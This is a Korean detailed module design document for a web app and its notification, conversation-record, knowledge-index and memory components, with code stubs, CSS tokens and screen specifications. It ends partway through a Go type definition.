# M-09 상세 모듈 설계: 웹 앱(SPA), 알림 전달, 대화 기록, 지식·색인, 기억

- 문서 ID: `M-09`
- 단계: Phase 4 (상세 모듈 설계)
- 작성일: 2026-12-14
- 담당 구성 요소: `CP-01` 웹 앱(`web/`), `CP-32` 알림 전달(`core`), `CP-33` 대화 기록(`core`), `CP-34` 자료와 색인(`core`), `CP-35` 기억(`core`)
- 근거 문서: `docs/30-architecture/architecture.md`, `docs/30-architecture/physical-schema.md`, `docs/30-architecture/data-protection.md`, `docs/10-planning/design-tokens.md`, `docs/10-planning/ux-concept.md`, `docs/00-governance/decisions.md` (OD-15, OD-28, OD-37, OD-38, OD-44, OD-45, OD-52, OD-66~OD-72, OD-84, OD-85, OD-88, OD-96, OD-108, OD-109, OD-115, OD-116, OD-121~OD-131, OD-134, OD-136, OD-141, OD-143, OD-144, OD-150, OD-152, OD-155, OD-156, OD-162~OD-170), `ADR-008`, `ADR-011`, `ADR-037`, `ADR-039`
- 상태: 확정 초안 (M0 구현 기준)

---

## 1. 모듈 범위와 실시간·데이터 흐름

이 문서는 사용자와 직접 마주하는 웹 프론트엔드(`CP-01`)와 `core` 역할의 사용자 대면 저장·전달 네 구성 요소(`CP-32`~`CP-35`)의 패키지 구조, 인터페이스 계약, 실패 계약, DB 스키마와 권한, 검증 시험을 정의한다.

1. **`CP-01` 웹 앱 (`web/`, React 19 + TypeScript SPA, Vite + npm, `OD-165`)**: `design-tokens.md` 기반 CSS 사용자 정의 속성, 10개 화면(`UX-S-01`~`UX-S-10`, 보안 센터 복원 `OD-164`), 레고 블록 조립·우선순위 키보드/버튼 조작, Brain 양식·글·비교 Diff·바로 적용, 대화 SSE `"이렇게 했어요"` 트레이스, 안전한 Markdown 렌더러(`TH-04`, `TH-12`), Web Audio API `"duck duck"` 합성기(`sound.notify.duckduck`).
2. **`CP-32` 알림 전달 (`core`)**: `F-710` 단일 중요도 표(`긴급/보통/낮음`), 10분 중복 억제 및 시간당 빈도 제한(`F-714`), 방해 금지(`F-715`), SSE 앱 안 전달(`ops.realtime_event` + `pg_advisory_xact_lock`, `OD-168`), Web Push RFC 8291 + VAPID 인터페이스 슬롯(`ADR-011`, `OD-155`).
3. **`CP-33` 대화 기록 (`core`)**: `D-07` 1년 보존, 30일 경과 `D-C3` 자리표시자 치환(`E-118` 곁 값 분리 `ADR-039`), 고유식별정보 원문 미저장(`DP-30`).
4. **`CP-34` 자료와 색인 (`core`)**: `D-12`/`D-13`, 업로드 출처 `external` 고정(`OD-68`), 대화 임시 첨부 24시간 만료(`OD-96`), 단일 트랜잭션 즉시 물리 삭제(`QA-18`, `OD-127`, `OD-131`), `VectorIndex` 인터페이스와 배치 DEK 복호화 기반 앱 내 코사인+어휘 하이브리드 검색(`ADR-037`, `OD-167`, `OD-169`).
5. **`CP-35` 기억 (`core`)**: `D-11` 자동 기억 쓰기(`OD-134`), `GP-8` 오염 차단(`F-907`), `owner`/`external`/`D-C3` 출처별 30일/180일 만료(`OD-67`), 대화 `"잊어줘"` 및 UI 잊기 동일 파이프라인(`F-913`, `OD-28`, `OD-69`), 제3자 개인정보 기억 등급·관리(`F-914`, `OD-66`).

```mermaid
flowchart LR
  subgraph browser["사용자 브라우저 (CP-01 React 19 SPA)"]
    UI["10개 화면 UX-S-01~UX-S-10"]
    MD["SafeMarkdown (외부 리소스 0)"]
    SSEClient["SSE EventSource + Last-Event-ID"]
    Audio["DuckDuckAudioSynth (Web Audio 0.7s)"]
    UI --> MD
    SSEClient --> UI
    SSEClient --> Audio
  end

  subgraph core["core 역할"]
    CP02["CP-02 API 관문 + SSE 스트림"]
    CP32["CP-32 알림 전달 (F-710/714/715)"]
    CP33["CP-33 대화 기록 (D-07)"]
    CP34["CP-34 자료와 색인 (VectorIndex)"]
    CP35["CP-35 기억 (F-906~914)"]
    Outbox["internal/lib/outboxappend (E-112 + advisory lock)"]
    CP32 --> Outbox
    Outbox -- "NOTIFY" --> CP02
  end

  subgraph others["연동 역할"]
    Guard["guard CP-23 (GP-1/2/7/8/9)"]
    Sandbox["sandboxd CP-25 (F-530 파일 검사)"]
    Egress["egress CP-09/CP-26 (임베딩 GP-3 / Web Push)"]
    Keys["keys CP-06 (배치 DEK / VAPID 서명)"]
  end

  UI -- "REST /api/v1" --> CP02
  CP02 -- "text/event-stream (GP-7 통과만)" --> SSEClient
  CP32 -- "GP-7" --> Guard
  CP32 -- "Push 암호문" --> Egress
  CP34 -- "파일 검사" --> Sandbox
  CP34 -- "GP-9 / 임베딩 GP-3" --> Guard
  CP34 -- "Embed" --> Egress
  CP34 -- "배치 DEK 풀기" --> Keys
  CP35 -- "GP-8 기억 검사" --> Guard
```

---

## 2. CP-01 웹 앱 (`web/`, React 19 + TypeScript SPA)

### 2.1 툴체인 및 디렉터리 구조 (`OD-165`, `ADR-008`, `ADR-013`)

- 빌드·패키지 관리: `npm`(`package-lock.json` 고정), `.npmrc`에 `ignore-scripts=true` 설정, React 19, Vite, TypeScript 5.x, `npm sbom` 생성(`OD-165`, `ADR-044`, `ADR-046`).
- 배포: `vite build` 정적 산출물을 `core`가 서빙한다. `web/`은 `AGPL-3.0-only`이며 `clients/ts`와 `spec/`만 참조한다. 외부 CDN 스크립트·웹폰트·이미지를 런타임에 절대 불러오지 않는다(`SR-19`). `Pretendard` 글꼴(SIL OFL)은 로컬 정적 자산으로 번들한다.

```text
web/
  package.json
  package-lock.json
  .npmrc                          # ignore-scripts=true
  vite.config.ts                  # /api/v1 프록시, strict CSP 메타
  index.html
  src/
    main.tsx
    App.tsx                       # 전역 레이아웃, 미리보기 배지(OD-121), 테마/모션 컨텍스트
    tokens/
      tokens.json                 # docs/10-planning/design-tokens.md 원본 값의 기계 판독 정본
      tokens.css                  # CSS 사용자 정의 속성 (Light / Dark / System / Reduced Motion)
      contrast.test.ts            # WCAG 2.2 AA(4.5:1 / 3:1) 전 조합 자동 검증 테스트
    api/
      client.ts                   # @duckduck/client 래퍼, 세션 쿠키·CSRF·재확인 헤더 처리
      sse.ts                      # Last-Event-ID 이어받기, 24시간 초과 시 목록 재조회(ADR-008)
    audio/
      duckduckSynth.ts            # Web Audio API "duck duck" 합성기(sound.notify.duckduck)
      notifyPolicy.ts             # 10대 무음·억제 규칙, 진동·화면 가장자리 빛내기·aria-live
    markdown/
      SafeMarkdown.tsx            # AST 허용 목록 렌더러 (외부 이미지/스크립트/HTML 0건)
    components/
      AppShell.tsx                # 상단/하단 내비게이션(홈, 활동 기록, 승인함, 마켓, 보안 센터, 설정)
      StatusBadge.tsx             # 색 + 아이콘 모양 + 글자 3중 표기(WCAG 2.2 1.4.1)
      ReauthModal.tsx             # 구조적 완화 시 F-805 본인 재확인 모달(OD-164)
      IsolationBanner.tsx         # E-83 격리 상태 배너(container_runc_dev / no_isolation)
      ApprovalCard.tsx            # UX-S-06 및 UX-S-10 공용 승인·차단 선택 카드(OD-152)
    screens/
      HomeScreen.tsx              # UX-S-01 홈 (에이전트 카드 + 알림함 + 빈 화면 CTA)
      CreateAgentWizard.tsx       # UX-S-02 에이전트 만들기 (4단계 5분 온보딩)
      AssemblyScreen.tsx          # UX-S-03 조립 (레고 블록 흐름 + 키보드/버튼 우선순위)
      BrainEditorScreen.tsx       # UX-S-04 뇌 편집기 (양식 + 글 + Diff + 바로 적용/후보/되돌리기)
      ActivityScreen.tsx          # UX-S-05 활동 기록 (한 일 + 앞으로 할 일 + 4단계 실행 상세)
      ApprovalsScreen.tsx         # UX-S-06 승인함 (기다리는 승인 + 차단 선택 + 처리한 승인)
      MarketScreen.tsx            # UX-S-07 마켓 (공식 + Plugin@Market + 검사 보고서 + 평가/동의)
      SecurityCenterScreen.tsx    # UX-S-08 보안 센터 (M0 복원, OD-164)
      SettingsScreen.tsx          # UX-S-09 설정 (알림·소리·방해 금지·테마·언어·데이터)
      ChatScreen.tsx              # UX-S-10 대화 (SSE 스트림 + "이렇게 했어요" + "잊어줘" 카드)
```

### 2.2 디자인 토큰 CSS 사용자 정의 속성 (`design-tokens.md` 엄격 준수)

`web/src/tokens/tokens.css`는 `design-tokens.md` 3장~10장의 값을 1비트도 바꾸지 않고 옮긴다. 화면과 컴포넌트는 기본 토큰 대신 역할 토큰만 사용한다.

```css
:root,
[data-theme="light"] {
  /* 기본 팔레트 (발췌) */
  --color-primary-50: #FFF5EC;
  --color-primary-300: #FFB687;
  --color-primary-400: #FF924D;
  --color-primary-500: #EE6600; /* 대표 따뜻한 에르메스 오렌지 */
  --color-primary-600: #DE5600;
  --color-primary-700: #B84006;
  --color-primary-950: #48190D;

  --color-neutral-0: #FFFFFF;
  --color-neutral-50: #FCFAF8;
  --color-neutral-100: #F5F2EF;
  --color-neutral-200: #EAE5E2;
  --color-neutral-500: #8C857F;
  --color-neutral-600: #6E6762;
  --color-neutral-700: #58514C;
  --color-neutral-800: #3F3935;
  --color-neutral-900: #2A2522;
  --color-neutral-950: #1A1613;

  /* 역할 토큰: 바탕과 글자 */
  --bg-canvas: var(--color-neutral-50);
  --bg-surface: var(--color-neutral-0);
  --bg-raised: var(--color-neutral-0);
  --bg-sunken: var(--color-neutral-100);
  --bg-selected: var(--color-primary-50);
  --text-default: var(--color-neutral-900);
  --text-secondary: var(--color-neutral-700);
  --text-placeholder: var(--color-neutral-600);
  --text-link: var(--color-primary-700);

  /* 역할 토큰: 주 버튼 (오렌지 위 어두운 글자 5.60:1, 흰 글자 절대 금지) */
  --action-primary-bg-default: var(--color-primary-500);
  --action-primary-bg-hover: var(--color-primary-400);
  --action-primary-bg-pressed: var(--color-primary-600);
  --action-primary-text: var(--color-neutral-950); /* #1A1613 */

  /* 테두리·초점·크기·간격 */
  --border-default: var(--color-neutral-200);
  --border-input: var(--color-neutral-500);
  --border-focus: var(--color-primary-700);
  --border-drop-target: var(--color-primary-600);
  --size-target-min: 44px;
  --size-focus-width: 2px;
  --size-focus-offset: 2px;
  --font-family-sans: "Pretendard", system-ui, -apple-system, sans-serif;
  --font-family-mono: ui-monospace, SFMono-Regular, Menlo, monospace;
  --motion-duration-fast: 120ms;
  --motion-duration-normal: 200ms;
  --motion-easing-standard: cubic-bezier(0.2, 0, 0, 1);
  --motion-easing-duck: cubic-bezier(0.34, 1.56, 0.64, 1);
}

[data-theme="dark"] {
  --bg-canvas: var(--color-neutral-950);
  --bg-surface: var(--color-neutral-900);
  --bg-raised: var(--color-neutral-800);
  --bg-sunken: var(--color-neutral-950);
  --bg-selected: var(--color-primary-950);
  --text-default: var(--color-neutral-50);
  --text-secondary: #D9D3CE;
  --text-placeholder: #B0A9A4;
  --text-link: var(--color-primary-300);
  --border-default: var(--color-neutral-800);
  --border-focus: var(--color-primary-300);
  --border-drop-target: var(--color-primary-400);
}

@media (prefers-reduced-motion: reduce) {
  :root {
    --motion-duration-fast: 0ms;
    --motion-duration-normal: 0ms;
  }
}
```

- **테마 전환**: 사용자는 설정(`UX-S-09`)에서 `light`, `dark`, `system`(기본값)을 고르며, `system`은 `window.matchMedia('(prefers-color-scheme: dark)')`를 구독해 `<html data-theme>`을 갱신한다.
- **UX-P-01 / UX-P-07 / UX-P-09**: 화면당 대표 오렌지 주 버튼은 1개만 둔다. 모든 버튼·입력 타깃은 최소 `44px x 44px`, 초점 테두리는 `2px solid var(--border-focus)`와 `outline-offset: 2px`를 적용한다. 모든 화면 문구는 `~해요` 체와 `ux-concept.md` UX-P-02 화면 표기를 따른다.

### 2.3 10개 화면(`UX-S-01`~`UX-S-10`)과 핵심 상호작용 설계

| 화면 ID | 라우트 | 핵심 기능과 상태 계약 |
|---|---|---|
| `UX-S-01` 홈 | `/` | 에이전트 카드 목록(이름, 한 줄 설명, 켜짐/꺼짐, 맡기는 정도, 방패 상태, 마지막 실행), 오늘/이전 알림함, 에이전트 0개 시 `"첫 에이전트 만들기"` 단독 CTA |
| `UX-S-02` 에이전트 만들기 | `/agents/new` | 4단계 마법사(1: 템플릿 <= 6개 / 빈 에이전트, 2: 이름·할 일·L1 기본값, 3: 필요한 연결만, 4: 쓰기 흉내 시험 실행 -> 켜기). 이탈 시 초안 저장 |
| `UX-S-03` 조립 | `/agents/:id/assembly` | **레고 블록 조립 흐름**: 기본 5단계(`시작 > 생각 > 행동 > 결과 > 답하기`) + 고급 9단계 토글. 플랫폼 기본 가드는 `{자물쇠}`로 고정(제거·순서 변경 불가, `OD-03`). 드래그 앤 드롭 시 호환 Slot만 오렌지 점선(`--border-drop-target`) 강조. **키보드·버튼 대안(`WCAG 2.2 2.5.7`)**: 블록별 `"꽂기"`, `"위로"`, `"아래로"` 버튼 + `Space`(들기/놓기)·`ArrowUp`/`ArrowDown`(순서 이동)·`Esc`(취소) + `aria-live="polite"` 안내. 변경 사항은 하단 바에 누적해 `"적용하기"` 시 불변 `Agent revision` 생성 |
| `UX-S-04` 뇌 편집기 | `/agents/:id/brain` | **양식 + 글 + Diff + 바로 적용**: 7칸 양식(목적, 성격과 말투, 해야 할 것, 하지 말 것, 먼저 물어볼 일, 할 줄 아는 일, 예시)과 본문 산세리프 전체 글 편집기(`F-203`, `OD-164`) 양방향 전환(비구조 구간은 읽기 전용 덩어리 보존). 좌우 나란히 시험 실행. 주 버튼 `"저장하고 바로 적용"`(`live`, 재시작 0회 `QA-03`), 더 보기 `"후보로 저장"`(`candidate`). 구조적 보안 완화 시에만 `ReauthModal` 표시(`OD-164`). 버전 기록 + 색+기호(`+`/`-`+취소선) Diff 비교(`F-212`) + 앞으로 새 버전을 만드는 되돌리기(`OD-10`, `OD-41`) |
| `UX-S-05` 활동 기록 | `/activity`, `/agents/:id/runs` | `"한 일"`(필터: 에이전트, 상태, 기간, 고급: 뇌/조립 버전)과 `"앞으로 할 일"`(예약, 감시 상한·중지, 대기 항목). 실행 상세는 시작·행동·결과·답하기 4단계 순서 + 방패 줄 + `OD-115` `"결과 모름"`/`"멈추는 중"` + `OD-123` 상태 우선순위 + `"즉시 멈춤"` 버튼(`QA-07`) |
| `UX-S-06` 승인함 | `/approvals` | 대기 승인 카드(1건씩 검토, 일괄 승인 금지)와 가드 차단 선택 카드(`OD-152`: `"가려서 보내기"`, `"보내지 않기"`, `"고쳐 쓰기"`). 4단 승인 범위(`OD-45`, `OD-88`: 이번 한 번 / 이 실행 동안 / 이 사이트에서 기한까지 최대 7일 / 항상) 및 매번 묻는 행동 잠금. `"처리한 승인"` 탭에서 사이트 허락 거두기 |
| `UX-S-07` 마켓 | `/market` | 공식 카탈로그 + 관리자 추가 커스텀 마켓(`Plugin@Market`), `F-627` 안전 검사 통과 배지, 평가(`<10`건 `"평가가 아직 적어요"`), 필수/선택 권한 분리 동의 모달(`UX-F-06`) |
| `UX-S-08` 보안 센터 | `/security` | **`OD-164` M0 복원 화면**: 상단 보호 상태 배너, `F-502` 격리 상태(`isolated` / `container_runc_dev` 경고 / `no_isolation` 긴급) + 관리자 재점검 버튼, 주간 가드 차단 목록, 대기 승인 요약, 플러그인 권한 철회, 연결된 계정(비밀 값 미표시 + 끊기 연쇄 확인), 격리 검사 기록, 감사 로그 해시 사슬 무결성 검증 버튼(`QA-17`), 기억·자료 삭제 진입점 |
| `UX-S-09` 설정 | `/settings` | 알림·소리(`"소리 들어 보기"` 버튼), 방해 금지, 테마(밝게/어둡게/기기 설정 따름), 글자 크기, 움직임 줄이기, 언어(한국어/영어), 고급 보기, 개발자 미리보기 안내(`OD-121`), 계정·작업 공간 관리 |
| `UX-S-10` 대화 | `/agents/:id/chat` | 메시지 입력 + 24시간 임시 파일 첨부(`OD-96`), SSE 실시간 스트리밍(`GP-7` 통과 조각만), 답 아래 `"이렇게 했어요"` 4단계 트레이스 줄(클릭 시 `UX-S-05` 해당 Run 이동), 인라인 승인 카드(`UX-S-06`과 실시간 동기화), `"잊어줘"` 잊기 결과 카드(`F-913`, Run 기록 보존 안내 포함 `OD-69`), 외부 출처 명령 경고 배지(`OD-127`) |

### 2.4 안전한 Markdown 렌더러 (`F-706`, `TH-04`, `TH-12`, `ADR-008`)

```ts
// web/src/markdown/SafeMarkdown.tsx
export interface SafeMarkdownProps {
  source: string;
  provenance: "platform" | "model" | "external" | "owner";
  onLinkClick?: (safeHref: string) => void;
}
```

1. **허용 AST 노드만 React 엘리먼트로 직접 생성한다**: `paragraph`, `heading(h2~h4)`, `strong`, `emphasis`, `inlineCode`, `codeBlock`, `blockquote`, `list`, `listItem`, `table`, `link`. `dangerouslySetInnerHTML`, 원시 HTML 파싱, `<script>`, `<style>`, `<iframe>`, `<svg>`, `<form>`은 파서 단계에서 평문 텍스트로 이스케이프한다(`TH-04`, `SR-23`).
2. **외부 이미지·리소스 완전 차단 (`TH-12`, `SR-19`)**: Markdown 이미지 구문 `![alt](https://...)`는 절대 `<img>` 태그를 생성하지 않는다. 대신 비활성 텍스트 배지 `[외부 이미지 차단됨: alt]`와 원문 URL 텍스트만 렌더링한다. HTTP 응답 헤더 CSP는 `default-src 'self'; script-src 'self'; img-src 'self' data:; style-src 'self'; connect-src 'self'; object-src 'none'; frame-ancestors 'none'`으로 잠근다.
3. **링크 안전성 (`SR-20`)**: `https:`와 `http:` 스킴만 허용한다(`javascript:`, `data:`, `vbscript:` 차단). 링크 라벨과 실제 목적지 호스트가 다르면 라벨 옆에 전체 목적지 도메인·경로를 명시한다.
4. **출처 시각 분리 (`SR-60`)**: `provenance !== "platform"`인 본문은 전용 말풍선 컨테이너 안에 격리 렌더링해, 에이전트 출력이 시스템 경고 배너나 승인 카드 UI를 위장하지 못하게 한다.

### 2.5 Web Audio API `"duck duck"` 합성기 (`sound.notify.duckduck`, `OD-15`, `OD-44`, `OD-155`)

```ts
// web/src/audio/duckduckSynth.ts
export type NotifyImportance = "urgent" | "normal" | "low";

export interface NotifyContext {
  importance: NotifyImportance;
  soundEnabled: boolean;
  quietHoursActive: boolean;
  allowUrgentInQuietHours: boolean;
  dedupeSuppressed: boolean;
  hourlyCapReached: boolean;      // urgent는 상한 면제
  viewingSameAgentChat: boolean;
  isDirectReply: boolean;
  isTestRun: boolean;
  isActiveAlertDevice: boolean;
  hapticEnabled: boolean;
  edgeGlowEnabled: boolean;
  reducedMotion: boolean;
}

export interface AudioNotifier {
  unlockByUserGesture(): Promise<void>;
  previewDuckDuck(): Promise<void>; // "소리 들어 보기" 버튼 전용 (자동 재생 금지)
  notify(ctx: NotifyContext, liveAnnouncement: string): Promise<{ sounded: boolean; vibrated: boolean }>;
}
```

- **음향 합성 규격**: 외부 오디오 파일 네트워크 요청 없이 Web Audio API(`OscillatorNode` + `BiquadFilterNode` 밴드패스 포먼트 스윕 650Hz -> 1350Hz -> 900Hz + `GainNode` 부드러운 15ms 어택·60ms 릴리즈 엔벨로프)로 `"duck"`(180ms) + 무음(110ms) + `"duck"`(210ms), **총 길이 약 0.65~0.70초**를 합성한다. 3초 미만 단일 재생으로 WCAG 2.2 1.4.2를 원천 충족하며 반복 재생하지 않는다.
- **소리 단일화 및 중요도 구분 (`OD-15`, `OD-44`, `OD-170`)**: `urgent`와 `normal` 모두 동일한 `sound.notify.duckduck` 한 토큰만 재생한다. `low`는 무음·무진동이다. 중요도는 화면 지속 배너(긴급: 닫을 때까지 유지, 보통: 8초), 진동 박자(`haptic.notify.normal`: `[80, 80, 80]`, `haptic.notify.urgent`: `[80, 80, 80, 400, 80, 80, 80]`), `aria-live`(`urgent`: `assertive`, `normal`: `polite`), 선택적 1초 비점멸 오렌지 화면 가장자리 빛내기(WCAG 2.2 2.3.1 준수)로 구분한다.
- **10대 억제 규칙 (`ux-concept.md` 6장)**: `low`, 방해 금지(긴급 예외 설정 제외), 10분 중복 억제, 시간당 6회 상한(긴급 제외), 같은 에이전트 대화/승인함 열람 중, 직접 요청 동기 응답, 기기 무음, 시험 실행, 비활성 울림 기기 조건 중 하나라도 참이면 소리를 생략하고 배너·알림함만 갱신한다.
- **앱 밖 전달 (`OD-155`)**: 첫 구현(M0)에서 `"duck duck"`은 앱 탭이 열려 있을 때만 재생한다. 앱이 닫힌 뒤의 Web Push는 기기 기본 소리를 쓴다.

---

## 3. CP-32 알림 전달 (`core`)

### 3.1 Go 패키지 구조

```text
internal/roles/core/internal/notify/
  registry.go                 # spec/registries/notification_events.json 로더 (F-710 단일 중요도 표)
  service.go                  # 알림 생성, 중요도 판정, GP-7 검사, 10분 중복 억제, 빈도·방해금지 계산
  outbox_emit.go              # internal/lib/outboxappend 호출 (pg_advisory_xact_lock + NOTIFY, OD-168)
  push_slot.go                # PushDeliverer 인터페이스 (M0 스텁/인터페이스, M1 RFC 8291 + VAPID 완성)
  push_crypto.go              # RFC 8291 AES-128-GCM + ECDH P-256 페이로드 암호화 (core 내부 전용, SP-08)
  preference.go               # acct.user_preference(E-103) 및 방해 금지/기기 설정 관리
  store.go                    # CP-05 기반 E-101~E-105 저장소 (core DB 계정)
```

### 3.2 핵심 인터페이스와 단일 중요도 표 (`F-710`, `OD-84`, `ADR-011`)

```go
package notify

import (
	"context"
	"time"

	"github.com/0xmhha/duckduck/internal/lib/ids"
)

type Importance string

const (
	ImportanceUrgent Importance = "urgent" // 긴급
	ImportanceNormal Importance = "normal" // 보통
	ImportanceLow    Importance = "low"    // 낮음
)

type DispatchInput struct {
	WorkspaceID        ids.WorkspaceID
	RecipientAccountID ids.AccountID
	AgentID            *ids.AgentID
	EventKind          string            // spec/registries/notification_events.json 닫힌 목록 (OD-168)
	AgentChosenLevel   *Importance       // agent_notice일 때만 low/normal 선택 가능 (urgent 불가)
	TargetRef          string            // 10분 중복 억제 키
	TemplateArgs       map[string]string // 플랫폼 틀 문구 인자 (비밀 금지)
	SourceRefs         map[string]string // run_id, approval_id 등 불투명 ID만
	MaxGrade           string            // D-C0 ~ D-C3
}

type DispatchResult struct {
	NotificationID ids.NotificationID
	Importance     Importance
	Deduplicated   bool // 10분 창 내 기존 알림 건수만 증가함
	SoundAllowed   bool
	HeldForDND     bool
	PushEnqueued   bool
}

// PushDeliverer는 ADR-011 결정 7의 3분할(CP-32 암호화 / keys VAPID 서명 / egress 송신) 슬롯이다.
type PushDeliverer interface {
	EnqueueWebPush(ctx context.Context, accountID ids.AccountID, importance Importance, payload PushPayload) error
}

type Service interface {
	Dispatch(ctx context.Context, in DispatchInput) (DispatchResult, error)
	FlushQuietHoursSummary(ctx context.Context, accountID ids.AccountID, now time.Time) error
	MarkRead(ctx context.Context, wsID ids.WorkspaceID, accountID ids.AccountID, ids []ids.NotificationID) error
}
```

#### 핵심 동작 규칙

1. **단일 중요도 표 (`F-710`, `OD-84`, `OD-116`, `OD-168`)**: `spec/registries/notification_events.json`에서 68종 `event_kind`의 중요도를 결정한다. `unlisted_event`는 `normal`로 매핑한다. DB `app.notification_rate_counter.event_kind`는 `OD-168`에 따라 비어 있지 않은 `snake_case` 형식 `CHECK`를 두고, 닫힌 목록 검증은 Go 서비스 계층에서 단일 정본으로 수행한다.
2. **10분 중복 억제 및 빈도 제한 (`F-714`, `SR-62`, `TH-43`)**:
   - `(workspace_id, recipient_account_id, agent_id, event_kind, target_ref)`가 최근 10분 창(사용자 설정 5/10/30/60분) 안에 이미 존재하면 새 소리를 울리지 않고 기존 `E-101`의 집계 건수만 증가시킨다.
   - 시간당 울림 횟수(기본 6회) 및 에이전트·Channel별 상한을 `app.notification_rate_counter`(`E-105`)에서 확인한다. `urgent`는 시간당 울림 상한에서 제외한다.
3. **방해 금지 (`F-715`, `OD-85`)**: 기본 `22:00~07:00`. `normal` 알림은 소리를 억제하고 방해 금지 종료 시각에 `held_notifications_summary`로 묶어 알린다. 승인·넘겨받기 대기 기한은 방해 금지 중에도 연장하지 않는다.
4. **GP-7 및 SSE Outbox (`ADR-008`, `OD-168`)**: 본문은 `guard` `GP-7`을 통과한 뒤에만 `app.notification`(`E-101`)에 저장한다. 동일 트랜잭션에서 `pg_advisory_xact_lock(hashtextextended(recipient_account_id::text, 0))`을 획득해 `ops.realtime_event`(`E-112`)의 `IDENTITY` 시퀀스가 커밋 순서와 역전되지 않게 보장한다(`OD-168` 결함 1 해소). `D-C3` 표지가 붙은 사건은 outbox에 본문을 싣지 않고 원본 ID 참조만 싣는다(`architecture.md` 3.4절).
5. **Web Push 슬롯 (`ADR-011` 결정 7, `SR-61`)**: `importance == low`는 푸시하지 않는다. 잠금 화면·푸시 본문에는 `D-C3`와 결정 버튼 없이 제목·짧은 문구·`"열기"` 링크만 담는다. `CP-32`가 `acct.notification_address`(`E-102`)의 `auth` 비밀로 RFC 8291 암호문을 만들고, `egress`가 `keys`(#10)에서 받은 ES256 VAPID 토큰만 붙여 전송해 `auth` 비밀이 `egress`에 노출되지 않게 한다.

### 3.3 소유 테이블과 PG 역할 (`CP-32`)

| 테이블 | 엔티티 | 범위 | 암호화 키 | PG 역할 권한 |
|---|---|---|---|---|
| `app.notification` | `E-101` | workspace | `E-18` workspace 데이터 키 | `core`(S,I,U,D), `retention`(s,D,M) |
| `acct.notification_address` | `E-102` | 계정 | `E-116` 계정 키 + 조회 HMAC | `core`(S,I,U,D), `retention`(s,D,M) |
| `acct.user_preference` | `E-103` | 계정 | `E-116` 계정 키 | `core`(S,I,U,D), `retention`(s,D,M) |
| `acct.messenger_link_code` | `E-104` | 계정 | 평문(`code_hmac`만 저장) | `core`(S,I,U,D), `retention`(s,D,M) |
| `app.notification_rate_counter` | `E-105` | workspace | `E-18` workspace 데이터 키 | `core`(S,I,U,D), `retention`(s,D,M) |

---

## 4. CP-33 대화 기록 (`core`)

### 4.1 Go 패키지 구조 및 인터페이스

```text
internal/roles/core/internal/conversation/
  service.go                  # 대화 생성·메시지 저장·조회·삭제·D-C3 자리표시자 분리(F-722)
  redact.go                   # 30일 경과 D-C3 곁 값 삭제 처리기(CP-13 연동, OD-109, OD-162)
  store.go                    # CP-05 기반 app.conversation(E-99), app.message(E-100), app.c3_side_value(E-118)
```

```go
package conversation

import (
	"context"
	"time"

	"github.com/0xmhha/duckduck/internal/lib/ids"
)

type AppendMessageInput struct {
	WorkspaceID    ids.WorkspaceID
	AgentID        ids.AgentID
	ConversationID ids.ConversationID
	AccountID      ids.AccountID
	Role           string // "user" | "assistant" | "system_notice"
	Channel        string // "app_chat" | "messenger"
	Content        string // GP-7/GP-8 통과 및 자리표시자 무력화 완료 문자열
	C3SideValues   []C3SideValue // 고유식별정보 원문 제외, 30일 보관 대상 D-C3 곁 값(ADR-039)
	AttachmentRefs []ids.DocumentID
	RunID          *ids.RunID
	Grade          string
	Provenance     []string
}

type Service interface {
	CreateConversation(ctx context.Context, wsID ids.WorkspaceID, agentID ids.AgentID, accountID ids.AccountID, title string) (Conversation, error)
	AppendMessage(ctx context.Context, in AppendMessageInput) (Message, error)
	ListRecentForContext(ctx context.Context, wsID ids.WorkspaceID, convID ids.ConversationID, limit int) ([]Message, error)
	DeleteMessages(ctx context.Context, wsID ids.WorkspaceID, msgIDs []ids.MessageID, actorID ids.AccountID) error
	RedactExpiredC3(ctx context.Context, wsID ids.WorkspaceID, now time.Time) (int64, error)
}
```

### 4.2 보존·D-C3 30일 치환·오류 계약 (`D-07`, `OD-109`, `OD-141`, `OD-162`)

- **보존 기한 1년**: `app.message.delete_after = created_at + 365일`. 기한 만료 행은 `CP-13` 보존 정리(`retention`)가 삭제하고 `D-94` 삭제 장부에 기록한다.
- **`D-C3` 30일 자리표시자 치환 (`OD-109`, `ADR-039`, `OD-162`)**:
  - 저장 시 `D-C3` 값은 `app.c3_side_value`(`E-118`, `delete_after = created_at + 30일`)에 D-C3 필드 키로 별도 암호화하고, `E-100.body.content`에는 종류 자리표시자(예: `[민감정보 가림]`)를 둔다.
  - 고유식별정보(주민등록번호 등) 원문은 `E-100`에도 `E-118`에도 절대 저장하지 않는다(`DP-30`, `OD-108`). 또한 `{{pii:...}}` 형태의 런타임 자리표시자는 저장 전 무조건 종류 표시로 무력화한다(`OD-131`, `TH-61`).
  - 30일 경과 시 `CP-13` 정리 작업이 `E-118` 곁 값 행을 물리 삭제하고 `E-100.c3_redacted_at = now()`를 기록해 나머지 대화 문맥은 1년간 유지한다.
- **앞 대화 로드 실패 (`OD-141`)**: 대화로 시작한 Run에서 `ListRecentForContext`가 실패하면 빈 이력으로 진행하지 않고 즉시 실패 반환해 Run을 안전 중단시킨다.

### 4.3 소유 테이블과 PG 역할 (`CP-33`)

| 테이블 | 엔티티 | 범위 | 암호화 키 | PG 역할 권한 |
|---|---|---|---|---|
| `app.conversation` | `E-99` | agent | `E-18` workspace 데이터 키 | `core`(S,I,U,D), `retention`(s,D,M) |
| `app.message` | `E-100` | agent | `E-18` + `E-118`(`D-C3`) | `core`(S,I,U,D), `retention`(s,D,M) |

---

## 5. CP-34 자료와 색인 (`core`)

### 5.1 Go 패키지 구조

```text
internal/roles/core/internal/knowledge/
  ingest.go                   # F-901 자료 올리기, CP-25 F-530 파일 검사, GP-9, 출처 external 고정(OD-68)
  chunker.go                  # F-903 결정적 문서 분할(토큰/문자 창 + 겹침) 및 임베딩 요청(GP-3, OD-38)
  vector_index.go             # VectorIndex 인터페이스(ADR-037, OD-169)
  index_encrypted_app.go      # M0 구현: 배치 DEK 풀기(OD-167) 기반 앱 내 코사인 + 어휘(BM25) 하이브리드 검색
  index_pgvector_slot.go      # SP-02 지연 초과 시 교체할 pgvector 어댑터 슬롯(ADR-037 후보 B)
  delete.go                   # F-905 단일 트랜잭션 즉시 물리 삭제(QA-18, OD-127, OD-131) + 24시간 임시 첨부(OD-96)
  store.go                    # CP-05 기반 E-108, E-109, E-110, E-118 및 원본 파일 저장소
```

### 5.2 `VectorIndex` 인터페이스와 암호화 앱 내 검색 (`ADR-037`, `OD-167`, `OD-169`)

```go
package knowledge

import (
	"context"
	"time"

	"github.com/0xmhha/duckduck/internal/lib/ids"
)

type ChunkRecord struct {
	ChunkID             ids.ChunkID
